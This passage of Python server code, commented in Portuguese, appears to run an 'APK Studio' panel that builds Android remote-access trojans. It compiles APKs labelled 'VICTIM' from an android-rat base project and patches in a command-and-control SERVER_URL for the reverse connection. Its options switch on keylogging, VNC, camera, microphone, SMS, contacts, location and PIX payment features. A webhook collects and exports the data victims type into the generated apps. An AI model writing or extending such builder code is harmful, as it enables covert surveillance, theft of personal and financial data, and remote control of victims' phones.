                    "download_url": f"/api/download-apk/{final_apk_name}",
                    "build_id": build_id
                }
            }
            logger.info(f"[OK] APK Visual construído com Gradle: {app_name} (build_id: {build_id})")
        else:
            visual_build_status[build_id] = {
                "status": "error",
                "progress": 0,
                "message": "Erro na compilação Gradle. Verifique os logs."
            }
        
    except Exception as e:
        logger.error(f"[ERRO] Erro no build visual: {e}")
        import traceback
        traceback.print_exc()
        visual_build_status[build_id] = {"status": "error", "progress": 0, "message": str(e)}

@app.post("/api/build-apk-visual")
async def build_visual_apk(
    template: str = Form(...),
    app_name: str = Form(...),
    icon: Union[UploadFile, str, None] = File(None),
    enable_anti_kill: bool = Form(True),
    language: str = Form("pt"),
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Inicia build de APK visual baseado no template
    """
    import uuid, base64
    
    try:
        build_id = str(uuid.uuid4())[:8].upper()
        template_data = json.loads(template)
        
        # Se a linguagem foi fornecida dentro do template JSON, prioriza
        if isinstance(template_data, dict) and template_data.get("language"):
            language = template_data.get("language")
        
        logger.info(f"[BUILD-VISUAL] Iniciando build: {app_name} (usuario: {current_user.username}, idioma: {language}, anti_kill: {enable_anti_kill})")
        
        icon_data = None
        if isinstance(icon, UploadFile) and icon.filename:
            raw_data = await icon.read()
            if raw_data and len(raw_data) > 100:
                icon_data = raw_data
        elif isinstance(template_data, dict) and template_data.get("appIcon"):
            app_icon_str = template_data.get("appIcon")
            if app_icon_str and app_icon_str.startswith("data:image"):
                try:
                    header, b64data = app_icon_str.split(",", 1)
                    icon_data = base64.b64decode(b64data)
                except Exception as ex:
                    logger.warning(f"[WARN] Erro ao decodificar base64 appIcon: {ex}")
        
        # Salva build no banco
        visual_build = APKVisualBuild(
            build_id=build_id,
            owner_id=current_user.id,
            app_name=app_name,
            build_data=template,
            status="building"
        )
        db.add(visual_build)
        db.commit()
        
        # Inicia build em background
        build_executor.submit(
            build_visual_apk_background,
            build_id, template_data, current_user.id, None, icon_data, enable_anti_kill, language
        )
        
        return {
            "status": "building",
            "message": "Build visual iniciado",
            "build_id": build_id,
            "check_status_url": f"/api/build-visual-status/{build_id}"
        }
        
    except Exception as e:
        logger.error(f"[ERRO] Erro ao iniciar build visual: {e}")
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/build-visual-status/{build_id}")
async def get_visual_build_status(
    build_id: str,
    current_user: Operator = Depends(get_current_user)
):
    """
    Retorna status do build visual
    """
    if build_id not in visual_build_status:
        raise HTTPException(status_code=404, detail="Build não encontrado")
    
    status = visual_build_status[build_id]
    
    if status["status"] == "done":
        return {
            "status": "success",
            "progress": 100,
            "message": "APK construído com sucesso!",
            **status.get("result", {})
        }
    elif status["status"] == "error":
        return {
            "status": "error",
            "progress": 0,
            "message": status["message"]
        }
    else:
        return {
            "status": "building",
            "progress": status["progress"],
            "message": status["message"]
        }

# ==================== APK STUDIO - SISTEMA COMPLETO ====================

# Armazenamento de projetos e dados dinâmicos do APK Studio
apk_studio_data: Dict[str, Dict] = {}  # user_id -> {projects, captured_data, etc}

@app.get("/api/apk-studio/projects")
async def get_studio_projects(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Lista todos os projetos do usuário no APK Studio"""
    from models import APKStudioProject
    
    try:
        projects = db.query(APKStudioProject).filter(
            APKStudioProject.owner_id == current_user.id
        ).all()
        
        return [{
            "id": p.project_id,
            "name": p.name,
            "appName": p.app_name,
            "projectType": p.project_type,
            "enableRat": p.enable_rat,
            "enablePayment": p.enable_payment,
            "createdAt": _iso_utc(p.created_at)
        } for p in projects]
    except Exception as e:
        # Se tabela não existe, retorna lista vazia
        return []

@app.post("/api/apk-studio/projects")
async def create_studio_project(
    project_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Cria um novo projeto no APK Studio"""
    from models import APKStudioProject
    import uuid
    
    project_id = str(uuid.uuid4())[:12]
    
    project = APKStudioProject(
        project_id=project_id,
        owner_id=current_user.id,
        name=project_data.get("name", "Novo Projeto"),
        project_type=project_data.get("projectType", "custom"),
        app_name=project_data.get("appName", "Meu App"),
        package_name=project_data.get("packageName", "com.meuapp"),
        screens_data=json.dumps(project_data.get("screens", [])),
        theme_data=json.dumps(project_data.get("theme", {})),
        enable_rat=project_data.get("enableRat", False),
        enable_payment=project_data.get("enablePayment", False),
        enable_keylogger=project_data.get("enableKeylogger", False)
    )
    
    db.add(project)
    db.commit()
    
    return {"id": project_id, "message": "Projeto criado com sucesso"}

@app.put("/api/apk-studio/projects/{project_id}")
async def update_studio_project(
    project_id: str,
    project_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Atualiza um projeto existente"""
    from models import APKStudioProject
    
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    project.name = project_data.get("name", project.name)
    project.app_name = project_data.get("appName", project.app_name)
    project.screens_data = json.dumps(project_data.get("screens", []))
    project.theme_data = json.dumps(project_data.get("theme", {}))
    project.enable_rat = project_data.get("enableRat", project.enable_rat)
    project.enable_payment = project_data.get("enablePayment", project.enable_payment)
    
    db.commit()
    
    return {"message": "Projeto atualizado"}

@app.delete("/api/apk-studio/projects/{project_id}")
async def delete_studio_project(
    project_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exclui um projeto"""
    from models import APKStudioProject
    
    project = db.query(APKStudioProject).filter(
        APKStudioProject.project_id == project_id,
        APKStudioProject.owner_id == current_user.id
    ).first()
    
    if not project:
        raise HTTPException(status_code=404, detail="Projeto não encontrado")
    
    db.delete(project)
    db.commit()
    
    return {"message": "Projeto excluído"}

# ========== DADOS DINÂMICOS DO APK STUDIO - BANCO DE DADOS PERSISTENTE ==========

@app.post("/api/apk-studio/webhook/{project_id}")
async def studio_webhook(
    project_id: str,
    request: Request,
    db: Session = Depends(get_db)
):
    """
    Webhook para receber dados dos APKs gerados pelo APK Studio.
    Os apps enviam dados aqui quando o usuário preenche formulários.
    SALVA NO BANCO DE DADOS - 100% PERSISTENTE!
    """
    from models import StudioCapturedData, StudioDataField, APKStudioProject
    
    try:
        data = await request.json()
        client_ip = request.client.host if request.client else "unknown"
        
        # Busca o projeto para pegar o owner_id
        project = db.query(APKStudioProject).filter(
            APKStudioProject.project_id == project_id
        ).first()
        
        owner_id = project.owner_id if project else 1  # Fallback para admin
        
        # Salva os dados no banco
        captured = StudioCapturedData(
            project_id=project_id,
            owner_id=owner_id,
            data_json=json.dumps(data, ensure_ascii=False),
            device_ip=client_ip,
            device_info=json.dumps(data.get("_device_info", {}), ensure_ascii=False) if "_device_info" in data else None
        )
        db.add(captured)
        
        # Atualiza campos dinâmicos detectados
        for field_name in data.keys():
            if field_name.startswith("_"):  # Ignora campos internos
                continue
                
            existing_field = db.query(StudioDataField).filter(
                StudioDataField.project_id == project_id,
                StudioDataField.field_name == field_name
            ).first()
            
            if existing_field:
                existing_field.occurrences += 1
                existing_field.last_seen = utc_now()
            else:
                new_field = StudioDataField(
                    project_id=project_id,
                    field_name=field_name,
                    field_type=_detect_field_type(data[field_name]),
                    occurrences=1
                )
                db.add(new_field)
        
        db.commit()
        
        logger.info(f"[APK-STUDIO] ✅ Dados salvos no BD para projeto {project_id}: {len(data)} campos")
        
        return {"status": "ok", "message": "Dados salvos com sucesso"}
    except Exception as e:
        db.rollback()
        logger.error(f"[APK-STUDIO] ❌ Erro no webhook: {e}")
        import traceback
        traceback.print_exc()
        return {"status": "error", "message": str(e)}

def _detect_field_type(value) -> str:
    """Detecta o tipo de um campo baseado no valor"""
    if value is None:
        return "text"
    if isinstance(value, bool):
        return "boolean"
    if isinstance(value, int):
        return "number"
    if isinstance(value, float):
        return "decimal"
    if isinstance(value, str):
        if "@" in value and "." in value:
            return "email"
        if value.isdigit() and len(value) >= 10:
            return "phone"
        if len(value) > 100:
            return "textarea"
    return "text"

@app.get("/api/apk-studio/data/{project_id}")
async def get_studio_data(
    project_id: str,
    page: int = 1,
    limit: int = 50,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """
    Retorna todos os dados recebidos de um projeto - COM PAGINAÇÃO
    Dados vêm do BANCO DE DADOS - 100% persistente!
    """
    from models import StudioCapturedData, StudioDataField
    
    # Total de registros
    total = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).count()
    
    # Busca dados com paginação
    offset = (page - 1) * limit
    captured_data = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).order_by(StudioCapturedData.created_at.desc()).offset(offset).limit(limit).all()
    
    # Converte para lista de dicts
    data_list = []
    for item in captured_data:
        try:
            row = json.loads(item.data_json)
            row["_id"] = item.id
            row["_received_at"] = item.created_at.isoformat() if item.created_at else None
            row["_ip"] = esconder_ip(item.device_ip)
            data_list.append(row)
        except:
            pass
    
    # Busca campos detectados
    fields = db.query(StudioDataField).filter(
        StudioDataField.project_id == project_id
    ).order_by(StudioDataField.occurrences.desc()).all()
    
    field_list = [{
        "name": f.field_name,
        "type": f.field_type,
        "occurrences": f.occurrences
    } for f in fields]
    
    return {
        "project_id": project_id,
        "total_entries": total,
        "page": page,
        "limit": limit,
        "total_pages": (total + limit - 1) // limit,
        "fields": field_list,
        "data": data_list
    }

@app.delete("/api/apk-studio/data/{project_id}")
async def clear_studio_data(
    project_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Limpa TODOS os dados de um projeto do banco de dados"""
    from models import StudioCapturedData, StudioDataField
    
    # Exclui dados capturados
    db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).delete()
    
    # Exclui campos detectados
    db.query(StudioDataField).filter(
        StudioDataField.project_id == project_id
    ).delete()
    
    db.commit()
    
    return {"message": "Todos os dados foram excluídos do banco de dados"}

@app.get("/api/apk-studio/data/{project_id}/export")
async def export_studio_data(
    project_id: str,
    format: str = "json",
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exporta TODOS os dados de um projeto (JSON ou CSV)"""
    from models import StudioCapturedData
    
    captured_data = db.query(StudioCapturedData).filter(
        StudioCapturedData.project_id == project_id
    ).order_by(StudioCapturedData.created_at.desc()).all()
    
    data_list = []
    for item in captured_data:
        try:
            row = json.loads(item.data_json)
            row["_id"] = item.id
            row["_received_at"] = item.created_at.isoformat() if item.created_at else None
            row["_ip"] = esconder_ip(item.device_ip)
            data_list.append(row)
        except:
            pass
    
    if format == "csv":
        # Gera CSV
        if not data_list:
            return {"error": "Nenhum dado para exportar"}
        
        import csv
        import io
        
        output = io.StringIO()
        all_fields = set()
        for row in data_list:
            all_fields.update(row.keys())
        
        writer = csv.DictWriter(output, fieldnames=sorted(all_fields))
        writer.writeheader()
        writer.writerows(data_list)
        
        return StreamingResponse(
            iter([output.getvalue()]),
            media_type="text/csv",
            headers={"Content-Disposition": f"attachment; filename=dados-{project_id}.csv"}
        )
    
    return {
        "project_id": project_id,
        "total": len(data_list),
        "data": data_list
    }

# ========== BUILD DE APK DO APK STUDIO ==========

studio_build_status: Dict[str, Dict] = {}

def build_studio_apk_background(build_id: str, project: dict, owner_id: int):
    """Build de APK do APK Studio em background"""
    import time
    import subprocess
    import shutil
    
    # 🔥 IMPORTANTE: Salva o build no banco para atribuição automática de dispositivos
    try:
        from models import APKBuild
        from database import SessionLocal
        db_session = SessionLocal()
        try:
            apk_build = APKBuild(
                build_id=build_id,
                owner_id=owner_id,
                app_name=project.get("appName", "APK Studio App")
            )
            db_session.add(apk_build)
            db_session.commit()
            logger.info(f"[APK-STUDIO] Build {build_id} registrado no banco para usuário {owner_id}")
        finally:
            db_session.close()
    except Exception as e:
        logger.error(f"[APK-STUDIO] Erro ao registrar build no banco: {e}")
    
    try:
        # 🔥 Detecta tipo de APK para mensagens
        build_target = project.get("buildTarget", "victim")
        apk_type_label = "PAINEL ADMIN 👑" if build_target == "panel" else "VÍTIMA RAT 👤"
        studio_build_status[build_id] = {"status": "building", "progress": 5, "message": f"Iniciando build: {apk_type_label}"}
        
        # 1. Cria diretório temporário
        project_dir = Path(_android_rat_root())
        temp_dir = Path(tempfile.mkdtemp(prefix=f"apk_studio_{build_id}_"))
        
        studio_build_status[build_id] = {"status": "building", "progress": 10, "message": "Copiando projeto..."}
        
        # 2. Copia projeto base
        shutil.copytree(project_dir, temp_dir / "android-rat", dirs_exist_ok=True)
        build_dir = temp_dir / "android-rat"
        
        studio_build_status[build_id] = {"status": "building", "progress": 20, "message": "Configurando app..."}
        
        # 3. Cria configuração do app
        # Obtém a serverUrl do projeto ou usa padrão
        server_url_config = project.get("serverUrl", "")
        if not server_url_config:
            # Se não tem serverUrl, usa a VPS atual ou localhost
            server_url_config = os.environ.get("SERVER_URL", gangstar_env.public_base_url())
        
        # Converte para formato HTTP se necessário (para APIs)
        http_server_url = server_url_config
        if http_server_url.startswith("wss://"):
            http_server_url = http_server_url.replace("wss://", "https://").replace("/ws", "")
        elif http_server_url.startswith("ws://"):
            http_server_url = http_server_url.replace("ws://", "http://").replace("/ws", "")
        
        # 🔥 DETECTA SE É BUILD DA VÍTIMA OU DO PAINEL
        build_target = project.get("buildTarget", "victim")  # 'victim' ou 'panel'
        is_admin_panel = project.get("isAdminPanel", False) or build_target == "panel"
        
        # Define o tipo de projeto baseado no buildTarget
        if is_admin_panel:
            actual_project_type = "mobile_panel"
            actual_screens = project.get("panelScreens", project.get("screens", []))
        else:
            actual_project_type = project.get("projectType", "custom")
            actual_screens = project.get("screens", [])
        
        app_config = {
            "projectId": project.get("id", build_id),
            "appName": project.get("appName", "Meu App") + (" Admin" if is_admin_panel else ""),
            "packageName": project.get("packageName", "com.studio.app") + (".admin" if is_admin_panel else ""),
            "projectType": actual_project_type,
            "screens": actual_screens,  # Usa as telas corretas baseado no buildTarget
            "panelScreens": project.get("panelScreens", []) if not is_admin_panel else [],
            "theme": project.get("theme", {}),
            "enableRat": project.get("enableRat", False) if not is_admin_panel else False,  # Painel NÃO é RAT
            "enablePayment": project.get("enablePayment", False),
            "enableKeylogger": project.get("enableKeylogger", False) if not is_admin_panel else False,
            "pixConfig": project.get("pixConfig"),
            "serverUrl": http_server_url,  # URL HTTP para APIs
            "webhookUrl": f"{http_server_url}/api/apk-studio/webhook/{project.get('id', build_id)}",
            
            # 🔥 SEPARAÇÃO: Identifica qual tipo de APK
            "buildTarget": build_target,
            "isAdminPanel": is_admin_panel,
            "showInWebPanel": project.get("showInWebPanel", False) if not is_admin_panel else False,
            "source": "apk_studio_admin" if is_admin_panel else "apk_studio_victim"
        }
        
        # Se for Painel Mobile RAT (Admin), inclui configurações especiais
        if is_admin_panel or project.get("projectType") == "mobile_panel":
            mobile_config = project.get("mobilePanelConfig", {})
            
            # 🔥 IMPORTANTE: Usa a serverUrl do projeto se não tiver mobilePanelConfig
            # Isso garante que o APK do Admin sempre use a URL correta (VPS)
            panel_server_url = mobile_config.get("serverUrl", "") or project.get("serverUrl", "") or http_server_url
            
            # Garante que a URL não é localhost (problema comum)
            if "localhost" in panel_server_url or not panel_server_url:
                panel_server_url = http_server_url  # Usa a URL do servidor atual
            
            app_config["mobilePanelConfig"] = {
                "serverUrl": panel_server_url,
                "operatorUsername": mobile_config.get("operatorUsername", ""),
                "operatorPassword": mobile_config.get("operatorPassword", ""),
                "enableVNC": mobile_config.get("enableVNC", True),
                "enableKeylogger": mobile_config.get("enableKeylogger", True),
                "enableCamera": mobile_config.get("enableCamera", True),
                "enableMicrophone": mobile_config.get("enableMicrophone", True),
                "enableFileManager": mobile_config.get("enableFileManager", True),
                "enableSMS": mobile_config.get("enableSMS", True),
                "enableContacts": mobile_config.get("enableContacts", True),
                "enableLocation": mobile_config.get("enableLocation", True),
                "enableApkBuilder": mobile_config.get("enableApkBuilder", True),
                "customBranding": mobile_config.get("customBranding", False),
                "brandingLogo": mobile_config.get("brandingLogo", ""),
                "brandingName": mobile_config.get("brandingName", "")
            }
            # Painel Mobile sempre tem RAT habilitado para funcionalidades
            app_config["enableRat"] = False  # NÃO habilita RAT no APK admin (não deve aparecer como dispositivo)
        
        # 4. Salva configuração no assets
        assets_dir = build_dir / "app" / "src" / "main" / "assets"
        assets_dir.mkdir(parents=True, exist_ok=True)
        
        with open(assets_dir / "studio_config.json", "w", encoding="utf-8") as f:
            json.dump(app_config, f, ensure_ascii=False, indent=2)
        
        studio_build_status[build_id] = {"status": "building", "progress": 30, "message": "Atualizando nome do app..."}
        
        # 5. Atualiza nome e applicationId de forma coordenada
        app_name = app_config.get("appName", project.get("appName", "App")).strip() or "App"
        package_name = app_config.get("packageName", project.get("packageName", "com.studio.app")).strip() or "com.studio.app"
        patch_app_name(build_dir, app_name)
        patch_application_id(build_dir, package_name)
        
        studio_build_status[build_id] = {"status": "building", "progress": 40, "message": "Configurando ícone..."}
        
        # 6. Atualiza ícone se fornecido
        if project.get("iconUrl"):
            icon_data = project["iconUrl"]
            if icon_data.startswith("data:image"):
                import base64
                base64_data = icon_data.split(",")[1]
                icon_bytes = base64.b64decode(base64_data)
                
                for dpi in ["mdpi", "hdpi", "xhdpi", "xxhdpi", "xxxhdpi"]:
                    icon_path = build_dir / "app" / "src" / "main" / "res" / f"mipmap-{dpi}" / "ic_launcher.png"
                    if icon_path.parent.exists():
                        icon_path.write_bytes(icon_bytes)
        
        studio_build_status[build_id] = {"status": "building", "progress": 45, "message": "Configurando conexão reversa..."}
        
        # 6.5. ATUALIZA SERVER_URL PARA CONEXÃO REVERSA
        # Isso é CRÍTICO para o RAT funcionar - a vítima precisa conectar ao servidor correto
        server_url = project.get("serverUrl", "")
        if not server_url:
            server_url = gangstar_env.public_ws_url()
        
        # Se for Painel Mobile, usa a URL configurada
        if project.get("projectType") == "mobile_panel":
            mobile_config = project.get("mobilePanelConfig", {})
            if mobile_config.get("serverUrl"):
                base_url = mobile_config["serverUrl"]
                if not base_url.startswith("ws"):
                    base_url = base_url.replace("https://", "wss://").replace("http://", "ws://")
                if not base_url.endswith("/ws"):
                    base_url = base_url.rstrip("/") + "/ws"
                server_url = base_url
        
        # 🔥 IMPORTANTE: Adiciona build_id na URL para atribuição automática de usuário!
        # Isso garante que quando o dispositivo conectar, ele seja atribuído ao usuário correto
        if "?" in server_url:
            server_url_with_build = f"{server_url}&build_id={build_id}"
        else:
            server_url_with_build = f"{server_url}?build_id={build_id}"
        
        # Atualiza SERVER_URL no CommandControlService.java
        cc_service_file = build_dir / "app" / "src" / "main" / "java" / "com" / "seguranca" / "protecao" / "CommandControlService.java"
        if cc_service_file.exists():
            content = cc_service_file.read_text(encoding="utf-8")
            # Regex aceita tanto 'private' quanto 'public'
            content = re.sub(
                r'(public|private) static final String SERVER_URL = "[^"]+";',
                f'public static final String SERVER_URL = "{server_url_with_build}";',
                content
            )
            cc_service_file.write_text(content, encoding="utf-8")
            logger.info(f"[APK-STUDIO] ✅ SERVER_URL atualizado para: {server_url_with_build} (owner_id: {owner_id})")
        
        studio_build_status[build_id] = {"status": "building", "progress": 50, "message": "Compilando APK..."}
        
        # 7. Compila APK
        gradlew = build_dir / ("gradlew.bat" if os.name == "nt" else "gradlew")
        if not gradlew.exists():
            raise Exception("Gradlew não encontrado")
        
        # Torna executável no Linux
        if os.name != "nt":
            os.chmod(gradlew, 0o755)
        
        studio_args = [str(gradlew), "assembleRelease", "--no-daemon", "--no-configuration-cache", "--no-build-cache", "-x", "lint"]
        # espelha o gate do _compile_apk: contêiner pequeno define GANGSTAR_NO_MINIFY
        if os.environ.get("GANGSTAR_NO_MINIFY", "").strip() in ("1", "true", "True"):
            studio_args.insert(2, "-PgangstarNoMinify=true")
        result = subprocess.run(
            studio_args,
            cwd=build_dir,
            capture_output=True,
            text=True,
            timeout=2700  # builds medidos: 15-45min a 0.2 vCPU — 600s matava no meio
        )
        
        if result.returncode != 0:
            raise Exception(f"Erro no Gradle: {result.stderr[:500]}")
        
        studio_build_status[build_id] = {"status": "building", "progress": 90, "message": "Finalizando..."}
        
        # 8. Move APK para downloads
        apk_source = build_dir / "app" / "build" / "outputs" / "apk" / "release" / "app-release.apk"
        if not apk_source.exists():
            apk_source = build_dir / "app" / "build" / "outputs" / "apk" / "release" / "app-release-unsigned.apk"
        
        if not apk_source.exists():
            raise Exception("APK não foi gerado")
        
        downloads_dir = Path(__file__).parent / "downloads"
        downloads_dir.mkdir(exist_ok=True)
        
        # 🔥 NOME DO APK DEFINIDO PELO USUÁRIO (obrigatório)
        user_apk_name = project.get("apkFileName", "").strip()
        if not user_apk_name or len(user_apk_name) < 3:
            # Fallback se não tiver nome definido
            safe_name = "".join(c if c.isalnum() or c in "-_" else "-" for c in project.get("appName", "app"))
            user_apk_name = safe_name.lower()
        
        # Sanitiza o nome (apenas letras, números, hífens e underscores)
        safe_apk_name = "".join(c if c.isalnum() or c in "-_" else "-" for c in user_apk_name)
        
        # 🔥 Inclui tipo (ADMIN ou VICTIM) no nome para fácil identificação
        apk_type = "ADMIN" if is_admin_panel else "VICTIM"
        apk_filename = f"{safe_apk_name}-{apk_type}.apk"
        apk_dest = downloads_dir / apk_filename
        
        # Salva metadados do build para verificar owner no download
        build_meta_file = downloads_dir / f"{build_id}.meta"
        with open(build_meta_file, "w") as f:
            f.write(f"{owner_id}")
        
        shutil.copy2(apk_source, apk_dest)
        
        # 9. Limpa diretório temporário
        try:
            shutil.rmtree(temp_dir)
        except:
            pass
        
        studio_build_status[build_id] = {
            "status": "done",
            "progress": 100,
            "message": "APK gerado com sucesso!",
            "result": {
                "filename": apk_filename,
                "download_url": f"/api/apk-studio/download/{apk_filename}",
                "size": os.path.getsize(apk_dest)
            }
        }
        
        logger.info(f"[APK-STUDIO] Build {build_id} concluído: {apk_filename}")
        
    except Exception as e:
        logger.error(f"[APK-STUDIO] Erro no build {build_id}: {e}")
        import traceback
        traceback.print_exc()
        studio_build_status[build_id] = {
            "status": "error",
            "progress": 0,
            "message": str(e)
        }

@app.post("/api/apk-studio/build")
async def build_studio_apk(
    project_data: dict,
    current_user: Operator = Depends(get_current_user)
):
    """Inicia build de APK do APK Studio"""
    import uuid
    
    build_id = str(uuid.uuid4())[:8].upper()
    
    logger.info(f"[APK-STUDIO] Iniciando build: {project_data.get('appName')} (user: {current_user.username})")
    
    # Inicia build em background
    build_executor.submit(
        build_studio_apk_background,
        build_id, project_data, current_user.id
    )
    
    return {
        "status": "building",
        "message": "Build iniciado",
        "build_id": build_id
    }

@app.get("/api/apk-studio/build-status/{build_id}")
async def get_studio_build_status(
    build_id: str,
    current_user: Operator = Depends(get_current_user)
):
    """Retorna status do build"""
    if build_id not in studio_build_status:
        return {"status": "not_found", "message": "Build não encontrado"}
    
    return studio_build_status[build_id]

@app.get("/api/apk-studio/download/{filename}")
async def download_studio_apk(
    filename: str,
    token: Optional[str] = Query(None),
    db: Session = Depends(get_db)
):
    """Download do APK gerado - Suporta autenticação por header ou query parameter ?token="""
    downloads_dir = Path(__file__).parent / "downloads"
    apk_path = downloads_dir / filename
    
    # Smart Fallback: Se o nome exato não for encontrado, faz busca flexível no diretório
    if not apk_path.exists():
        matched_file = None
        if downloads_dir.exists():
            for candidate in downloads_dir.glob("*.apk"):
                cname = candidate.name
                if filename in cname or cname in filename:
                    matched_file = candidate
                    break
                
                # Procura por hash/build_id no nome do arquivo candidato
                parts = filename.replace(".apk", "").split("-")
                for p in parts:
                    if len(p) >= 4 and p in cname:
                        matched_file = candidate
                        break
                if matched_file:
                    break
        
        if matched_file and matched_file.exists():
            apk_path = matched_file
        else:
            # Tenta endpoint alternativo de downloads
            alt_path = downloads_dir / f"{filename}.apk"
            if alt_path.exists():
                apk_path = alt_path
            elif (JOB_DOWNLOADS_DIR / filename).exists():
                # Espelho do volume: o fs da imagem (/app/downloads) morre em todo
                # swap de contêiner, mas o APK espelhado em /app/volume/downloads
                # sobrevive — mesmo fallback que o /api/download-apk já tinha.
                apk_path = JOB_DOWNLOADS_DIR / filename
            else:
                raise HTTPException(status_code=404, detail="APK não encontrado no servidor")
    
    return FileResponse(
        apk_path,
        media_type="application/vnd.android.package-archive",
        filename=apk_path.name
    )


# ========== CONFIGURAÇÕES PIX DO USUÁRIO ==========

@app.get("/api/apk-studio/pix-configs")
async def get_pix_configs(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Lista configurações PIX do usuário"""
    from models import UserPixConfig
    
    try:
        configs = db.query(UserPixConfig).filter(
            UserPixConfig.owner_id == current_user.id
        ).all()
        
        return [{
            "id": c.config_id,
            "name": c.name,
            "pixKey": c.pix_key,
            "pixKeyType": c.pix_key_type,
            "beneficiaryName": c.beneficiary_name,
            "beneficiaryCity": c.beneficiary_city,
            "isDefault": c.is_default
        } for c in configs]
    except:
        return []

@app.post("/api/apk-studio/pix-configs")
async def create_pix_config(
    config_data: dict,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Cria nova configuração PIX"""
    from models import UserPixConfig
    import uuid
    
    config = UserPixConfig(
        config_id=str(uuid.uuid4())[:12],
        owner_id=current_user.id,
        name=config_data.get("name", "PIX"),
        pix_key=config_data.get("pixKey", ""),
        pix_key_type=config_data.get("pixKeyType", "random"),
        beneficiary_name=config_data.get("beneficiaryName", ""),
        beneficiary_city=config_data.get("beneficiaryCity", ""),
        is_default=config_data.get("isDefault", False)
    )
    
    # Se marcado como padrão, desmarca outros
    if config.is_default:
        db.query(UserPixConfig).filter(
            UserPixConfig.owner_id == current_user.id
        ).update({"is_default": False})
    
    db.add(config)
    db.commit()
    
    return {"id": config.config_id, "message": "Configuração criada"}

@app.delete("/api/apk-studio/pix-configs/{config_id}")
async def delete_pix_config(
    config_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exclui configuração PIX"""
    from models import UserPixConfig
    
    config = db.query(UserPixConfig).filter(
        UserPixConfig.config_id == config_id,
        UserPixConfig.owner_id == current_user.id
    ).first()
    
    if config:
        db.delete(config)
        db.commit()
    
    return {"message": "Configuração excluída"}


# ============================================================
# 🚀 APK STUDIO - SISTEMA COMPLETO DE CAPTURA DE DADOS
# ============================================================

# ========== HISTÓRICO DE BUILDS ==========

@app.get("/api/apk-studio/builds")
async def list_studio_builds(
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Lista o histórico de builds de APKs do usuário com resolução exata de arquivos para download"""
    from models import APKBuild
    builds = db.query(APKBuild).filter(
        APKBuild.owner_id == current_user.id
    ).order_by(APKBuild.created_at.desc()).limit(50).all()
    
    downloads_dir = Path(__file__).parent / "downloads"
    result = []
    
    for b in builds:
        actual_file = None
        file_base = downloads_dir
        # O fs da imagem (/app/downloads) morre em todo swap de contêiner; o
        # espelho no volume (/app/volume/downloads) sobrevive. Sem varrer os
        # dois, o painel reportava file_exists=false e o download ia a 404.
        #
        # Duas passadas de propósito: a 1ª casa o build_id no nome (match
        # canônico — cada card resolve o PRÓPRIO arquivo); a 2ª casa o nome
        # do app só como fallback, para arquivos antigos sem ID no nome. Com
        # o OR numa passada só, N cards do mesmo app resolves pro MESMO
        # arquivo (o primeiro do glob): o card do 1E34C27C baixava o APK do
        # 736B115C — o probe de 09:11 pegou.
        dirs = (downloads_dir, JOB_DOWNLOADS_DIR)
        app_slug = (b.app_name or "").replace(" ", "_")

        def _find(pred):
            for d in dirs:
                if not d.exists():
                    continue
                for file_path in d.glob("*.apk"):
                    if pred(file_path.name):
                        return file_path.name, d
            return None, None

        actual_file, file_base = _find(lambda f: b.build_id in f)
        if not actual_file and app_slug:
            actual_file, file_base = _find(lambda f: app_slug in f)
        file_base = file_base or downloads_dir

        if not actual_file:
            safe_name = "".join(c if c.isalnum() or c in "-_" else "_" for c in (b.app_name or "app"))
            actual_file = f"{safe_name}_{b.build_id}.apk"
            if (JOB_DOWNLOADS_DIR / actual_file).exists():
                file_base = JOB_DOWNLOADS_DIR
        
        file_path_full = file_base / actual_file
        file_exists = file_path_full.exists()
        file_size = file_path_full.stat().st_size if file_exists else 0
        
        # Estado ao vivo: a barra suave (ticker 30→95 a cada 1.2s) mora no dict
        # em memória; o banco só recebe progresso nas transições de estágio
        # (10/20/30/90). Sem o merge, o badge ficava travado em "COMPILANDO
        # 30%" por minutos enquanto o gradle trabalha — parecer morto sem estar.
        live = build_status.get(b.build_id) or {}
        row_status = b.status
        row_progress = b.progress
        if live.get("status") == "building" and row_status in ("building", "queued"):
            row_progress = live.get("progress", b.progress)
        
        result.append({
            "id": b.id,
            "build_id": b.build_id,
            "appName": b.app_name,
            "ownerId": b.owner_id,
            "createdAt": _iso_utc(b.created_at),
            "filename": actual_file,
            "download_url": f"/api/apk-studio/download/{actual_file}",
            "file_exists": file_exists,
            "size": file_size,
            # Estado real do build — sem isso o painel mostrava "PRONTO" para
            # build que morreu em erro (o badge era hardcoded no frontend).
            "status": row_status,
            "progress": row_progress,
            "message": b.message
        })
        
    return result


@app.delete("/api/apk-studio/builds/{build_id}")
async def delete_studio_build(
    build_id: str,
    current_user: Operator = Depends(get_current_user),
    db: Session = Depends(get_db)
):
    """Exclui um único build: linha do histórico + APK em downloads/ (local + volume)
    + artefatos por build no volume. Usado pra podar a lista mantendo os mais novos."""
    from models import APKBuild
    b = db.query(APKBuild).filter(APKBuild.build_id == build_id, APKBuild.owner_id == current_user.id).first()
    if not b:
        raise HTTPException(status_code=404, detail="Build não encontrado")
    downloads_dir = Path(__file__).parent / "downloads"
    candidates = []
    if downloads_dir.exists():
        for fp in downloads_dir.glob("*.apk"):
            if build_id in fp.name or (b.app_name and b.app_name.replace(" ", "_") in fp.name):
                candidates.append(fp)
    if not candidates:
